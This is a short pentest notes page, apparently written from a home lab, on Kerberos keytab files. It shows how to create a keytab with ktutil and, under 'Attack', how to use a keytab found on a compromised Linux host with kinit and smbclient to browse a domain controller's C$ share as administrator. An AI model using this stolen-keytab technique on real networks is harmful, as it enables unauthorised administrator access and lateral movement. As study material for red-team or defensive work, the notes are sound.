# Keytab

## Concept

Keytab file is for the developed automation file to access Kerberos-enabled network resources in a user's behalf

## Generate Keytab

```bash
jieliau@oseplinux:/tmp$ ktutil 
ktutil:  addent -password -p administrator@XDRLAB.LOCAL -k 1 -e rc4-hmac
Password for administrator@XDRLAB.LOCAL: 
ktutil:  wkt /tmp/administrator.keytab
ktutil:  quit
```

## Attack

If you got into one Linux box and found the keytab file, you can use kinit to import this keytab file to perform any actions on behalf this user&#x20;

```bash
# To kinit the keytab file
jieliau@oseplinux:/tmp$ kinit administrator@XDRLAB.LOCAL -k -t /tmp/administrator.keytab

# Refresh the key expiration
jieliau@oseplinux:/tmp$ kinit -R

# Perform smbclient to browse C driver on WinAD2019
jieliau@oseplinux:/tmp$ smbclient -k -U "XDRLAB.LOCAL\administrator" //winad2019.xdrlab.local/C$ 
WARNING: The option -k|--kerberos is deprecated!
Try "help" to get a list of possible commands.
smb: \> ls
  $Recycle.Bin                      DHS        0  Tue Feb  7 14:02:41 2023
  Config.Msi                        DHS        0  Mon Sep  9 20:37:22 2024
  Documents and Settings          DHSrn        0  Wed Feb  8 06:00:30 2023
```
